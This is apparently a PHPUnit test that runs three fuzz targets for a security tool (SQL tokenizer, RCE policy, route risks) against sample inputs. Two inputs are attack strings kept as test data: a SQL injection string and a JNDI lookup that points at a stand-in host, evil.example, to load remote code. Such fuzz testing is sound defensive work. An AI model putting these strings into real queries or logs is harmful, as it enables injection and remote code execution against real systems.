<?php

declare(strict_types=1);

use PHPUnit\Framework\TestCase;

require_once __DIR__ . '/../vendor/autoload.php';

/**
 * The fuzz targets in fuzz/ run cleanly.
 */
final class TestFuzzTargets extends TestCase
{
    public function testFuzzTargetsExecuteCleanly(): void
    {
        foreach (['SqlTokenizerFuzz.php', 'RcePolicyFuzz.php', 'RouteRisksFuzz.php'] as $file) {
            $config = new class {
                /** @var callable|null */
                public $target = null;
                public function setTarget(callable $target): void { $this->target = $target; }
            };
            require __DIR__ . '/../fuzz/' . $file;
            self::assertIsCallable($config->target, "No target set by {$file}");
            ($config->target)("1' OR 1=1 --");
            ($config->target)('/users/{id}');
            ($config->target)('${jndi:ldap://evil.example/a}');
        }
    }
}
